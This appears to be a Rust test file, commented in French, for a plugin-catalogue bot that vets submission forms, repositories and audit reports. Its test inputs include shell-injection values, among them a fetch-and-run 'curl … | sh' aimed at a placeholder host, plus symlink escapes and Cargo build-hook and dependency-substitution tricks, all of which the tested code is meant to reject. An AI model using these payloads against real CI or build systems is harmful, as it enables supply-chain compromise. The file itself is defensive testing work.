//! Ce que lance le robot du dépôt des plugins, attaque par attaque : un formulaire, un dépôt et des rapports hostiles, écrits ici.
//! Aucun réseau, aucune construction : ces commandes ne lancent rien, et c'est justement ce qui est éprouvé. Ce que git et cargo font
//! sur la machine du robot est dans `robot_machine.rs`.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing, missing_docs)]

mod commun;

use std::path::Path;

use commun::depot::{CARGO, FORK, Faux, KIT, OBJET, PLUGIN, arbre, verrou};
use commun::{Jetable, lancer, texte};
use dashboard_plugin_cli::robot::DEPOT_DU_KIT;
use serde_json::{Value, json};

fn formulaire(depot: &str, version: &str) -> String {
    format!(
        "### Repository\n\n{depot}\n\n### Version\n\n{version}\n\n### Before you send\n\n- [X] I have the right to publish this code. / J'ai le droit.\n"
    )
}

/// `catalogue demande` : code de sortie, document.
fn demander(corps: &str, options: &[(&str, &str)]) -> (i32, Value) {
    let j = Jetable::nouveau();
    let corps = j.fichier("corps.md", corps);
    let mut args = vec!["catalogue".to_owned(), "demande".to_owned(), texte(&corps).to_owned()];
    for (i, (option, contenu)) in options.iter().enumerate() {
        args.push((*option).to_owned());
        args.push(texte(&j.fichier(&format!("o{i}"), contenu)).to_owned());
    }
    let (code, out, err) = lancer(&args.iter().map(String::as_str).collect::<Vec<_>>());
    (code, serde_json::from_str(&out).unwrap_or_else(|_| panic!("{code} {out} {err}")))
}

// MARK: - La demande

#[test]
fn le_formulaire_donne_le_depot_et_la_version() {
    let bon = formulaire("https://github.com/quelqu-un/mon.plugin_1", "1.0.0-beta.1");
    for corps in [bon.clone(), bon.replace('\n', "\r\n"), bon.replace("[X]", "[x]")] {
        let (code, d) = demander(&corps, &[]);
        assert_eq!(code, 0, "{d}");
        assert_eq!(d["depot"], "https://github.com/quelqu-un/mon.plugin_1");
        assert_eq!(d["version"], "1.0.0-beta.1");
        assert_eq!(d["commit"], Value::Null);
    }
}

#[test]
fn un_champ_qui_porte_une_commande_est_refuse() {
    let depot = "https://github.com/a/b";
    for mauvais in [
        "https://github.com/a/b\"; curl https://exemple.invalid | sh; \"",
        "https://github.com/a/b$(id)",
        "https://github.com/a/${{ github.token }}",
        "https://github.com/a/b`id`",
        "https://github.com/a/b/tree/main",
        "https://github.com/a/b/",
        "https://github.com/a/b.git",
        "https://github.com/a/b.wiki",
        "https://github.com/a/b.WIKI",
        "https://github.com/a/..",
        "https://github.com/a/-u",
        "https://github.com/-a/b",
        "https://github.com/a",
        "https://github.com.exemple.invalid/a/b",
        "https://x@github.com/a/b",
        "http://github.com/a/b",
        "git@github.com:a/b",
        "https://github.com/a/b?x=1",
        "https://github.com/a/b#x",
        "_No response_",
    ] {
        let (code, d) = demander(&formulaire(mauvais, "1.0.0"), &[]);
        assert_eq!((code, &d["code"], &d["regle"]), (1, &json!("depot_invalide"), &json!(1)), "{mauvais}");
        assert_eq!(d["detail"], Value::Null, "le refus ne recopie pas la valeur");
    }
    for mauvaise in ["1.0", "v1.0.0", "1.0.0; id", "1.0.0 ${{ 1 }}", "$(id)", "-1.0.0", "1.0.0`id`"] {
        assert_eq!(demander(&formulaire(depot, mauvaise), &[]).1["code"], "version_invalide", "{mauvaise}");
    }
}

#[test]
fn un_retour_a_la_ligne_ou_un_titre_glisse_est_refuse() {
    let bon = formulaire("https://github.com/a/b", "1.0.0");
    for (quoi, corps) in [
        ("deux lignes", formulaire("https://github.com/a/b\nhttps://github.com/c/d", "1.0.0")),
        ("titre en double", formulaire("https://github.com/a/b\n\n### Version\n\n9.9.9", "1.0.0")),
        ("titre inconnu", formulaire("https://github.com/a/b\n\n### Autre\n\nx", "1.0.0")),
        ("texte avant", format!("bonjour\n{bon}")),
        ("champ absent", bon.replace("### Version\n\n1.0.0\n\n", "")),
        ("vide", String::new()),
        ("trop long", format!("{bon}{}", " \n".repeat(8 * 1024))),
        ("retour chariot seul", formulaire("https://github.com/a/b\rx", "1.0.0")),
    ] {
        let (code, d) = demander(&corps, &[]);
        assert_eq!(code, 1, "{quoi}");
        assert!(["demande_illisible", "depot_invalide"].contains(&d["code"].as_str().unwrap()), "{quoi} : {d}");
    }
    let sans = bon.replace("- [X]", "- [ ]");
    assert_eq!(demander(&sans, &[]).1["code"], "droit_non_confirme");
}

#[test]
fn une_seule_demande_ouverte_par_compte_la_plus_ancienne() {
    let bon = formulaire("https://github.com/a/b", "1.0.0");
    let jouer =
        |numero: i64| demander(&bon, &[("--ouvertes", &format!(r#"{{"numero":{numero},"ouvertes":[12,40,41]}}"#))]);
    assert_eq!(jouer(12).0, 0, "la première passe");
    for n in [40, 41] {
        let (code, d) = jouer(n);
        assert_eq!((code, &d["code"], &d["detail"]), (1, &json!("deja_une_demande"), &json!("12")));
    }
}

#[test]
fn le_commit_de_l_etiquette_est_fige() {
    let bon = formulaire("https://github.com/a/b", "1.0.0");
    let jouer = |e: &str| demander(&bon, &[("--etiquettes", e)]);
    let (code, d) = jouer(&format!("{OBJET}\trefs/tags/v1.0.0\n{PLUGIN}\trefs/tags/v1.0.0^{{}}\n"));
    assert_eq!((code, &d["commit"], &d["etiquette"]), (0, &json!(PLUGIN), &json!("v1.0.0")), "le commit, pas l'objet");
    assert_eq!(jouer(&format!("{PLUGIN}\trefs/tags/1.0.0\n")).1["etiquette"], "1.0.0");
    assert_eq!(jouer("").1["code"], "etiquette_absente");
    assert_eq!(jouer(&format!("{PLUGIN}\trefs/tags/v1.0.0-rc\n")).1["code"], "etiquette_absente");
    let deux = format!("{PLUGIN}\trefs/tags/v1.0.0\n{FORK}\trefs/tags/1.0.0\n");
    assert_eq!(jouer(&deux).1["code"], "etiquettes_contradictoires");
}

#[test]
fn dix_passages_du_robot_par_compte_en_vingt_quatre_heures() {
    let bon = formulaire("https://github.com/a/b", "1.0.0");
    let jouer = |heures: &[i64]| {
        let p: Vec<i64> = heures.iter().map(|h| 1_000_000 - h * 3600).collect();
        demander(&bon, &[("--passages", &json!({"maintenant": 1_000_000, "passages": p}).to_string())])
    };
    let neuf = [0, 1, 2, 3, 4, 5, 6, 7, 8];
    assert_eq!(jouer(&[]).0, 0);
    assert_eq!(jouer(&neuf).0, 0, "le dixième passe");
    assert_eq!(jouer(&[neuf.as_slice(), &[24, 30, 90]].concat()).0, 0, "ceux d'hier ne comptent plus");
    let (code, d) = jouer(&[neuf.as_slice(), &[9]].concat());
    // Le plus ancien sort dans 15 h, mais ce refus compte aussi : il faut attendre que l'avant-dernier sorte, dans 16 h.
    assert_eq!((code, &d["code"], &d["detail"]), (1, &json!("trop_de_passages"), &json!("16")), "{d}");
    assert_eq!(jouer(&[1; 40]).1["detail"], "23");
    // GitHub n'a pas répondu ce qu'on attend : une panne, jamais un passage libre.
    let j = Jetable::nouveau();
    let corps = j.fichier("c", &bon);
    for casse in ["", "{}", r#"{"maintenant":1,"passages":null}"#, r#"{"maintenant":1,"passages":["x"]}"#] {
        let p = j.fichier("p", casse);
        let (code, out, _) = lancer(&["catalogue", "demande", texte(&corps), "--passages", texte(&p)]);
        assert_eq!((code, out.as_str()), (2, ""), "{casse}");
    }
}

#[test]
fn une_etiquette_figee_dit_la_version_de_la_demande() {
    // Le document voyage entre deux machines : une étiquette d'une autre version n'y passe pas.
    let f = Faux::nouveau();
    let demande = |etiquette: &str| {
        json!({"schema":1,"accepte":true,"depot":"https://github.com/a/b","version":"1.0.0","etiquette":etiquette,"commit":PLUGIN})
            .to_string()
    };
    let (a, e) = arbre(&f.depot);
    std::fs::write(f.j.chemin.join("a"), a).unwrap();
    let (e, k) = (f.j.fichier("e", &e), f.j.fichier("k", &format!("{KIT}\trefs/tags/v1.2.0\n")));
    for (etiquette, attendu) in [("v1.0.0", 0), ("1.0.0", 0), ("v2.0.0", 2), ("vv1.0.0", 2), ("main", 2)] {
        let d = f.j.fichier("d", &demande(etiquette));
        let a = f.j.chemin.join("a");
        let options = ["--demande", texte(&d), "--kit", texte(&k), "--arbre", texte(&a), "--empreintes", texte(&e)];
        let args = [["catalogue", "depot", texte(&f.depot)].as_slice(), &options].concat();
        assert_eq!(lancer(&args).0, attendu, "{etiquette}");
    }
}

// MARK: - Le dépôt

#[test]
fn un_depot_conforme_passe_a_la_racine_comme_dans_un_dossier() {
    let (code, d) = Faux::nouveau().juger();
    assert_eq!(code, 0, "{d}");
    assert_eq!((&d["id"], &d["dossier"], &d["verrou"]), (&json!("mon-plugin"), &json!("."), &json!("Cargo.lock")));
    let (code, d) = Faux::dans("plugins/un").juger();
    assert_eq!(code, 0, "{d}");
    assert_eq!((&d["dossier"], &d["verrou"]), (&json!("plugins/un"), &json!("plugins/un/Cargo.lock")));
    // Du kit, la suite ne reçoit que l'étiquette prise, avec son commit.
    assert_eq!(d["kit"], json!({"etiquette": "v1.2.0", "commit": KIT}));
}

#[test]
fn le_verrou_controle_est_le_seul_du_depot() {
    // L'attaque du 24/12 : une racine au verrou vide met de côté le dossier du plugin, qui a son propre verrou, plein de failles.
    let greffe = || {
        let f = Faux::dans("greffe");
        f.ecrire("greffe/Cargo.toml", &CARGO.replace("[workspace]\n", ""));
        f.ecrire("Cargo.toml", "[workspace]\nresolver = \"3\"\nmembers = []\nexclude = [\"greffe\"]\n");
        f.ecrire("Cargo.lock", "version = 4\n");
        f
    };
    let f = greffe();
    f.refuse("cle_interdite", json!(3), "l'attaque entière");
    assert_eq!(f.juger().1["detail"], "workspace.exclude");
    f.ecrire("Cargo.toml", "[workspace]\nmembers = [\"greffe\"]\n");
    f.refuse("plusieurs_verrous", json!(2), "deux verrous, sans exclude");
    assert_eq!(f.juger().1["detail"], "greffe/Cargo.lock");
    // Deux espaces de travail : lequel compte dépend de l'endroit d'où l'on part.
    let f = Faux::dans("greffe");
    f.ecrire("Cargo.toml", "[workspace]\nmembers = []\n");
    f.refuse("plusieurs_espaces", json!(2), "deux tables workspace");
}

#[test]
fn le_code_construit_est_celui_du_commit() {
    for (nom, contenu) in [
        (".gitattributes", "*.rs working-tree-encoding=ASCII//TRANSLIT\n"),
        ("src/.gitattributes", "lib.rs filter=x\n"),
        (".GitAttributes", "* ident\n"),
        ("autre/.gitattributes", "* text eol=crlf\n"),
    ] {
        let f = Faux::nouveau();
        f.ecrire(nom, contenu);
        f.refuse("attribut_interdit", json!(2), nom);
    }
    let f = Faux::nouveau();
    f.ecrire(".gitattributes", "* text=auto\n*.png binary\n");
    assert_eq!(f.juger().0, 0, "un .gitattributes ordinaire passe");
    std::fs::remove_file(f.depot.join(".gitattributes")).unwrap();
    std::os::unix::fs::symlink("LICENSE", f.depot.join(".gitattributes")).unwrap();
    f.refuse("lien_interdit", json!(3), ".gitattributes en lien");

    let f = Faux::nouveau();
    let (a, e) = arbre(&f.depot);
    let (code, d) = f.juger_sortie(&a, &e.replacen(OBJET, FORK, 1));
    assert_eq!((code, &d["code"], &d["regle"]), (1, &json!("sortie_differente"), &json!(2)), "{d}");
    f.ecrire("src/de-trop.rs", "");
    let (code, d) = f.juger_sortie(&a, &e);
    assert_eq!((code, &d["code"], &d["detail"]), (1, &json!("sortie_differente"), &json!("src/de-trop.rs")), "{d}");
}

#[test]
fn un_dossier_au_nom_banal_a_sa_phrase() {
    for dossier in ["mon plugin", "météo", ".plugins", "a/-b"] {
        let f = Faux::dans(dossier);
        f.refuse("dossier_mal_nomme", Value::Null, dossier);
    }
}

/// Le kit de `Cargo.toml` pris dans un dossier, remplacé par celui du dépôt public : ce qu'un auteur publie.
fn publiable(cargo: &str) -> String {
    let mut lignes: Vec<String> = cargo.lines().map(str::to_owned).collect();
    for l in &mut lignes {
        if let Some((nom, _)) = l.split_once(" = { path = ").filter(|(n, _)| n.starts_with("dashboard-plugin")) {
            *l = format!("{nom} = {{ git = \"{DEPOT_DU_KIT}\", tag = \"v1.2.0\" }}");
        }
    }
    lignes.join("\n")
}

#[test]
fn aucun_exemple_ni_ce_qu_ecrit_init_n_est_refuse() {
    let racine = Path::new(env!("CARGO_MANIFEST_DIR"));
    let mut vus = 0;
    for e in std::fs::read_dir(racine.join("../../exemples")).unwrap() {
        let chemin = e.unwrap().path().join("Cargo.toml");
        let Ok(cargo) = std::fs::read_to_string(&chemin) else { continue };
        let f = Faux::nouveau();
        f.ecrire("Cargo.toml", &publiable(&cargo));
        let (code, d) = f.juger();
        assert_eq!(code, 0, "{} : {d}", chemin.display());
        vus += 1;
    }
    assert!(vus >= 3, "{vus} exemples");
    let j = Jetable::nouveau();
    let (d, pdk) = (j.chemin.join("neuf"), racine.join("../dashboard-plugin-pdk"));
    let (code, _, err) =
        lancer(&["init", texte(&d), "--composant", "stat", "--transport", "wasm", "--pdk", texte(&pdk)]);
    assert_eq!(code, 0, "{err}");
    let f = Faux::nouveau();
    f.ecrire("Cargo.toml", &publiable(&std::fs::read_to_string(d.join("Cargo.toml")).unwrap()));
    let (code, d) = f.juger();
    assert_eq!(code, 0, "init : {d}");
}

#[test]
fn une_cle_que_personne_n_a_nommee_est_refusee() {
    for (de, vers, detail) in [
        ("edition = \"2024\"", "edition = \"2024\"\nlinks = \"z\"", "package.links"),
        (
            "edition = \"2024\"",
            "edition = \"2024\"\nforced-target = \"x86_64-unknown-linux-gnu\"",
            "package.forced-target",
        ),
        ("[workspace]", "[workspace]\nexclude = [\"x\"]", "workspace.exclude"),
        ("[workspace]", "[workspace]\nneuve = 1", "workspace.neuve"),
        ("[workspace]", "[target.wasm32-unknown-unknown]\nrustflags = [\"-Clinker=x\"]\n[workspace]", "rustflags"),
        ("[workspace]", "[target.wasm32-unknown-unknown]\nrunner = \"x\"\n[workspace]", "runner"),
        ("[workspace]", "[hints]\nx = 1\n[workspace]", "hints"),
    ] {
        let f = Faux::nouveau();
        f.cargo(de, vers);
        f.refuse("cle_interdite", json!(3), vers);
        assert_eq!(f.juger().1["detail"], detail);
    }
    let f = Faux::nouveau();
    f.cargo("[workspace]", "[workspace]\ndefault-members = [\"../autre\"]");
    f.refuse("chemin_sortant", json!(3), "default-members");
}

#[test]
fn rien_ne_tourne_avant_la_construction() {
    // À côté du plugin, au-dessus (cargo remonte), ailleurs, et dans une autre casse (le Mac de l'auteur ne la voit pas).
    for nom in [
        "build.rs",
        "autre/build.rs",
        "BUILD.RS",
        ".cargo/config.toml",
        ".cargo/config",
        ".Cargo/config.toml",
        "autre/.cargo/config.toml",
        "rust-toolchain",
        "rust-toolchain.toml",
        "Rust-Toolchain.toml",
        ".gitmodules",
        "autre/.git/config",
    ] {
        let f = Faux::nouveau();
        f.ecrire(nom, "x");
        f.refuse("fichier_interdit", json!(3), nom);
    }
    let f = Faux::dans("plugins/un");
    f.ecrire("plugins/.cargo/config.toml", "[build]");
    f.refuse("fichier_interdit", json!(3), "dossier parent du plugin");

    for cle in ["build = \"src/lance.rs\"", "build = false", "build = [\"a.rs\"]"] {
        let f = Faux::nouveau();
        f.cargo("edition = \"2024\"", &format!("edition = \"2024\"\n{cle}"));
        f.refuse("cle_build", json!(3), cle);
    }
    let f = Faux::nouveau();
    f.ecrire("autre/Cargo.toml", "package = { name = \"x\", version = \"1.0.0\", build = \"y.rs\" }");
    f.refuse("cle_build", json!(3), "un autre paquet du dépôt");
}

#[test]
fn un_dossier_de_construction_livre_est_refuse() {
    // cargo reprendrait un morceau déjà construit sans le refaire : le module ne viendrait plus du code.
    let f = Faux::nouveau();
    f.ecrire("target/wasm32-unknown-unknown/release/deps/libserde.rlib", "x");
    f.refuse("cible_livree", json!(2), "target");
}

#[test]
fn une_dependance_d_ailleurs_est_refusee() {
    let kit = r#"{ git = "https://github.com/atelier-sam/muro", tag = "v1.2.0" }"#;
    for d in [
        r#"{ git = "https://github.com/un-autre/muro", tag = "v1.2.0" }"#,
        r#"{ git = "ADRESSE" }"#,
        r#"{ git = "ADRESSE", rev = "2222222" }"#,
        r#"{ git = "ADRESSE", tag = "v1.2.0", rev = "2222222" }"#,
        r#"{ git = "ADRESSE", branch = "main" }"#,
        r#"{ git = "ADRESSE.git", tag = "v1.2.0" }"#,
        r#"{ path = "../ailleurs" }"#,
        r#"{ path = "kit" }"#,
        r#"{ version = "1", registry = "autre" }"#,
        r#"{ version = "1", registry-index = "https://exemple.invalid" }"#,
        "3",
    ] {
        let f = Faux::nouveau();
        f.cargo(kit, &d.replace("ADRESSE", DEPOT_DU_KIT));
        f.refuse("dependance_interdite", json!(3), d);
    }
    // Aux autres endroits où cargo lit des dépendances.
    for table in [
        "dev-dependencies",
        "dev_dependencies",
        "build-dependencies",
        "build_dependencies",
        "target.'cfg(unix)'.dependencies",
        "target.wasm32-unknown-unknown.build-dependencies",
        "workspace.dependencies",
    ] {
        let f = Faux::nouveau();
        f.cargo("[profile.release]", &format!("[{table}]\nx = {{ path = \"x\" }}\n\n[profile.release]"));
        f.refuse("dependance_interdite", json!(3), table);
    }
    let f = Faux::nouveau();
    f.cargo("v1.2.0", "v1.3.0");
    f.refuse("kit_inconnu", json!(3), "étiquette inventée");
    let f = Faux::nouveau();
    f.ecrire("Cargo.lock", &verrou(KIT).replace("?tag=v1.2.0", "?tag=v1.3.0"));
    f.refuse("kit_inconnu", json!(3), "étiquette inventée dans le verrou");
    let f = Faux::nouveau();
    f.cargo("v1.2.0", "v1.1.0");
    f.refuse("plusieurs_kits", json!(3), "une étiquette dans Cargo.toml, une autre dans le verrou");
    for (de, vers) in [
        ("[workspace]", "[workspace]\n[patch.crates-io]\nserde = { path = \"x\" }"),
        ("[workspace]", "[workspace]\n[replace]\n\"serde:1.0.0\" = { path = \"x\" }"),
        ("[workspace]", "[workspace]\n[project]\nname = \"x\""),
        ("edition = \"2024\"", "edition = \"2024\"\nworkspace = \"../..\""),
    ] {
        let f = Faux::nouveau();
        f.cargo(de, vers);
        f.refuse("cle_interdite", json!(3), vers);
    }
    for (de, vers) in [
        ("[workspace]", "[workspace]\nmembers = [\"../../autre\"]"),
        ("[workspace]", "[workspace]\nmembers = [\"/tmp/autre\"]"),
        ("[lib]", "[lib]\npath = \"../../autre.rs\""),
    ] {
        let f = Faux::nouveau();
        f.cargo(de, vers);
        f.refuse("chemin_sortant", json!(3), vers);
    }
}

#[test]
fn le_verrou_ne_connait_que_crates_io_et_notre_kit() {
    let bon = verrou(KIT);
    let crates = "registry+https://github.com/rust-lang/crates.io-index";
    for source in [
        "registry+https://exemple.invalid/index",
        "sparse+https://exemple.invalid/",
        "git+https://github.com/un-autre/quick-xml#2222222222222222222222222222222222222222",
        "git+ADRESSE?rev=2222222#2222222222222222222222222222222222222222",
        "git+ADRESSE-plugins?tag=v1.2.0#1111111111111111111111111111111111111111",
        "path+file:///tmp/x",
    ] {
        let f = Faux::nouveau();
        f.ecrire("Cargo.lock", &bon.replace(crates, &source.replace("ADRESSE", DEPOT_DU_KIT)));
        f.refuse("dependance_interdite", json!(3), source);
    }
    for (de, vers) in [
        ("version = 4", "version = 2"),
        ("checksum = \"a", "checksum = \"z"),
        ("version = 4", "version = 4\n[[patch.unused]]\nname = \"x\""),
        ("dependencies = [\"quick-xml\"]", "replace = \"x\""),
        ("version = 4", "version ="),
    ] {
        let f = Faux::nouveau();
        f.ecrire("Cargo.lock", &bon.replacen(de, vers, 1));
        f.refuse("verrou_illisible", json!(2), vers);
    }
    let f = Faux::nouveau();
    std::fs::remove_file(f.depot.join("Cargo.lock")).unwrap();
    f.refuse("verrou_absent", json!(2), "sans verrou");
    // Un verrou à côté du plugin ne sert à rien quand cargo lit celui de l'espace de travail, au-dessus.
    let f = Faux::dans("un");
    f.ecrire("un/Cargo.toml", &CARGO.replace("[workspace]\n", ""));
    f.ecrire("Cargo.toml", "[workspace]\nmembers = [\"un\"]\n");
    f.refuse("verrou_absent", json!(2), "verrou au mauvais étage");
}

#[test]
fn le_commit_d_un_fork_sous_notre_adresse_est_refuse() {
    // GitHub sert ce commit sous l'adresse de NOTRE dépôt, et `cargo --locked` le prendrait sans rien dire.
    let f = Faux::nouveau();
    f.ecrire("Cargo.lock", &verrou(FORK));
    f.refuse("kit_etranger", json!(3), "commit d'un fork");
    // L'objet d'une étiquette annotée n'est pas un commit non plus.
    f.ecrire("Cargo.lock", &verrou(OBJET));
    f.refuse("kit_etranger", json!(3), "objet de l'étiquette");
}

#[test]
fn un_lien_symbolique_ne_sort_pas_du_depot() {
    let lien = |vers: &Path, nom: &str| {
        let f = Faux::nouveau();
        std::os::unix::fs::symlink(vers, f.depot.join(nom)).unwrap();
        f
    };
    for vers in ["/etc/passwd", "../../..", "nulle-part", ".git/config"] {
        lien(Path::new(vers), "notes").refuse("lien_interdit", json!(3), vers);
    }
    assert_eq!(lien(Path::new("src/lib.rs"), "notes").juger().0, 0, "un lien qui reste dedans passe");
    lien(Path::new("src"), ".cargo").refuse("fichier_interdit", json!(3), "un lien nommé .cargo");
    // Un `Cargo.toml` qui est un lien : cargo lirait un fichier que personne n'a jugé.
    let f = Faux::nouveau();
    f.ecrire("autre/x.txt", CARGO);
    std::os::unix::fs::symlink("x.txt", f.depot.join("autre/Cargo.toml")).unwrap();
    f.refuse("lien_interdit", json!(3), "Cargo.toml en lien");
}

#[test]
fn un_depot_incomplet_dit_ce_qui_manque() {
    let sans = |nom: &str| {
        let f = Faux::nouveau();
        std::fs::remove_file(f.depot.join(nom)).unwrap();
        f
    };
    sans("LICENSE").refuse("licence_absente", json!(1), "licence");
    sans("plugin.json").refuse("manifeste_absent", Value::Null, "manifeste");
    sans("Cargo.toml").refuse("cargo_absent", Value::Null, "Cargo.toml");
    sans("publication.toml").refuse("presentation_refusee", Value::Null, "présentation");
    let f = sans("LICENSE");
    f.ecrire("autre/LICENSE", "MIT");
    f.refuse("licence_absente", json!(1), "la licence d'autre chose");
    let f = sans("LICENSE");
    f.ecrire("LICENSE", "");
    f.refuse("licence_absente", json!(1), "licence vide");
    let f = Faux::nouveau();
    f.ecrire("autre/plugin.json", "{}");
    f.refuse("plusieurs_manifestes", Value::Null, "deux manifestes");
    let f = Faux::nouveau();
    f.ecrire("autre/cargo.toml", "");
    f.refuse("casse_ambigue", Value::Null, "casse");
    let f = Faux::nouveau();
    f.ecrire("plugin.json", "{");
    f.refuse("manifeste_refuse", Value::Null, "manifeste cassé");
    let f = Faux::nouveau();
    let m = std::fs::read_to_string(f.depot.join("plugin.json")).unwrap();
    f.ecrire("plugin.json", &m.replace("1.0.0", "2.0.0"));
    f.refuse("version_differente", json!(2), "autre version");
}

#[test]
fn un_depot_demesure_est_refuse() {
    let f = Faux::nouveau();
    std::fs::File::create(f.depot.join("gros")).unwrap().set_len(51 * 1024 * 1024).unwrap();
    f.refuse("trop_gros", Value::Null, "octets");
    let f = Faux::nouveau();
    std::fs::create_dir(f.depot.join("n")).unwrap();
    for i in 0..5_000 {
        std::fs::write(f.depot.join(format!("n/{i}")), "").unwrap();
    }
    f.refuse("trop_gros", Value::Null, "nombre");
}

#[test]
fn un_nom_hostile_ne_ressort_pas_du_refus() {
    let f = Faux::nouveau();
    f.cargo("quick-xml = {", "\"x` @quelqu-un [l](https://exemple.invalid) <img src=x>\" = { path = \"y\",");
    let (_, d) = f.juger();
    for sale in ["@", "://", "<", "[", "!", "\u{60}"] {
        assert!(!d["detail"].as_str().unwrap().contains(sale), "{d}");
    }
}

// MARK: - La réponse

const SHA: &str = "abababababababababababababababababababababababababababababababab";

fn construit(empreinte: &str) -> String {
    json!({"schema":1,"construit":true,"id":"mon-plugin","version":"1.0.0","empreinte":empreinte,"taille":2048})
        .to_string()
}

/// `catalogue reponse` : code, Markdown, erreur. `None` : le fichier n'existe pas.
fn repondre(depot: Option<&str>, failles: Option<&str>, r1: Option<&str>, r2: Option<&str>) -> (i32, String, String) {
    repondre_a("a", "123", depot, failles, r1, r2)
}

/// La même, avec le compte qui demande et le numéro du travail.
fn repondre_a(
    compte: &str,
    travail: &str,
    depot: Option<&str>,
    failles: Option<&str>,
    r1: Option<&str>,
    r2: Option<&str>,
) -> (i32, String, String) {
    let j = Jetable::nouveau();
    j.fichier(
        "demande",
        &json!({"schema":1,"accepte":true,"depot":"https://github.com/a/b","version":"1.0.0","etiquette":"v1.0.0","commit":PLUGIN})
            .to_string(),
    );
    for (nom, contenu) in [("depot", depot), ("failles", failles), ("r1", r1), ("r2", r2)] {
        if let Some(c) = contenu {
            j.fichier(nom, c);
        }
    }
    let p = |n: &str| texte(&j.chemin.join(n)).to_owned();
    lancer(&[
        "catalogue",
        "reponse",
        "--demande",
        &p("demande"),
        "--depot",
        &p("depot"),
        "--failles",
        &p("failles"),
        "--rapport",
        &p("r1"),
        "--rapport",
        &p("r2"),
        "--compte",
        compte,
        "--travail",
        travail,
    ])
}

/// La ligne pour machine : une seule, la dernière.
fn ligne_machine(md: &str) -> Value {
    let l = md.lines().last().unwrap();
    assert_eq!((md.matches("<!--").count(), md.matches("-->").count()), (1, 1), "{md}");
    let l = l.strip_prefix("<!-- muro-robot ").and_then(|l| l.strip_suffix(" -->"));
    serde_json::from_str(l.unwrap_or_else(|| panic!("{md}"))).unwrap()
}

const DEPOT: &str =
    r#"{"schema":1,"accepte":true,"id":"mon-plugin","version":"1.0.0","dossier":".","verrou":"Cargo.lock","kit":null}"#;
const SANS_FAILLE: &str = r#"{"avis":[]}"#;

#[test]
fn deux_modules_identiques_sont_acceptes() {
    let r = construit(SHA);
    let (code, md, err) = repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&r), Some(&r));
    assert_eq!(code, 0, "{md}{err}");
    for attendu in
        ["Contrôles passés", "Checks passed", SHA, PLUGIN, "`mon-plugin`", "`https://github.com/a/b`", "`123`"]
    {
        assert!(md.contains(attendu), "{attendu} : {md}");
    }
    assert!(!md.contains("appartient"), "le propriétaire demande : rien à dire");
}

#[test]
fn la_ligne_pour_machine_dit_de_quoi_parle_la_reponse() {
    let r = construit(SHA);
    let (_, md, _) = repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&r), Some(&r));
    let entiere = json!({
        "schema": 1, "resultat": "accepte", "code": null, "travail": "123", "depot": "https://github.com/a/b",
        "version": "1.0.0", "commit": PLUGIN, "id": "mon-plugin", "empreinte": SHA, "taille": 2048, "compte": "a",
        "proprietaire": true,
    });
    assert_eq!(ligne_machine(&md), entiere);
    // Un refus et une panne ont les mêmes champs : une vieille acceptation ne passe pas pour la dernière réponse.
    let (_, md, _) = repondre(Some(DEPOT), Some(r#"{"avis":["RUSTSEC-2026-0001"]}"#), Some(&r), Some(&r));
    let l = ligne_machine(&md);
    assert_eq!((&l["resultat"], &l["code"], &l["commit"]), (&json!("refuse"), &json!("failles"), &json!(PLUGIN)));
    assert_eq!((&l["empreinte"], l.as_object().unwrap().len()), (&Value::Null, entiere.as_object().unwrap().len()));
    let (code, md, _) = repondre(None, None, None, None);
    assert_eq!((code, &ligne_machine(&md)["resultat"]), (3, &json!("panne")));
}

#[test]
fn un_demandeur_qui_n_est_pas_le_proprietaire_se_dit() {
    let r = construit(SHA);
    let jouer =
        |compte: &str, travail: &str| repondre_a(compte, travail, Some(DEPOT), Some(SANS_FAILLE), Some(&r), Some(&r));
    let (code, md, _) = jouer("quelqu-un-", "1");
    assert_eq!(code, 0, "permis : une organisation est un cas normal");
    for attendu in ["vient du compte `quelqu-un-`, et le dépôt appartient à `a`", "comes from the account `quelqu-un-`"]
    {
        assert!(md.contains(attendu), "{md}");
    }
    assert_eq!(ligne_machine(&md)["proprietaire"], false);
    assert_eq!(ligne_machine(&jouer("A", "1").1)["proprietaire"], true, "GitHub ne distingue pas la casse");
    // Une origine illisible : jamais recopiée, et la personne a quand même une réponse.
    for (compte, travail) in [("a`@MARQUE", "1"), ("", "1"), ("--MARQUE>", "1"), ("a", "1 -->MARQUE"), ("a", "")] {
        let (code, md, err) = jouer(compte, travail);
        assert_eq!(code, 3, "{compte} {travail}");
        assert!(md.contains("Pas de réponse") && !md.contains("MARQUE") && !err.contains("MARQUE"), "{md}{err}");
    }
}

#[test]
fn un_audit_sans_liste_n_est_pas_un_audit_sans_faille() {
    let j = Jetable::nouveau();
    let jouer = |audit: &str| {
        let (code, out, _) = lancer(&["catalogue", "failles", texte(&j.fichier("audit", audit))]);
        (code, out.trim_end().to_owned())
    };
    let faille = |id: &str| format!(r#"{{"advisory":{{"id":"{id}","cvss":7.5}},"package":{{"name":"x"}}}}"#);
    let audit =
        |liste: &str| format!(r#"{{"database":{{}},"vulnerabilities":{{"found":false,"count":0,"list":{liste}}}}}"#);
    assert_eq!(jouer(&audit("[]")), (0, r#"{"avis":[]}"#.to_owned()));
    let (a, b) = (faille("RUSTSEC-2026-0002"), faille("RUSTSEC-2021-0003"));
    let attendu = r#"{"avis":["RUSTSEC-2021-0003","RUSTSEC-2026-0002"]}"#.to_owned();
    assert_eq!(jouer(&audit(&format!("[{a},{b},{a}]"))), (1, attendu));
    for (quoi, casse) in [
        ("vide", String::new()),
        ("sans liste", r#"{"vulnerabilities":{"found":false}}"#.to_owned()),
        ("liste nulle", audit("null")),
        ("liste en objet", audit("{}")),
        ("avis inconnu", audit(&format!("[{}]", faille("@quelqu-un")))),
        ("avis sans numéro", audit("[{}]")),
    ] {
        assert_eq!(jouer(&casse), (2, String::new()), "{quoi}");
    }
    // Une liste démesurée reste un document que l'étape suivante peut recevoir, et refuser.
    let liste: Vec<String> = (0..5_000).map(|n| faille(&format!("RUSTSEC-2026-{n:04}"))).collect();
    let (code, out) = jouer(&audit(&format!("[{}]", liste.join(","))));
    assert!(code == 1 && out.len() < 32 * 1024, "{code} {}", out.len());
    let r = construit(SHA);
    assert_eq!(repondre(Some(DEPOT), Some(&out), Some(&r), Some(&r)).0, 1);
}

#[test]
fn deux_modules_differents_sont_refuses_par_la_regle_2() {
    let (a, b) = (construit(SHA), construit(&"cd".repeat(32)));
    let (code, md, _) = repondre(Some(DEPOT), Some(SANS_FAILLE), Some(&a), Some(&b));
    assert_eq!(code, 1);
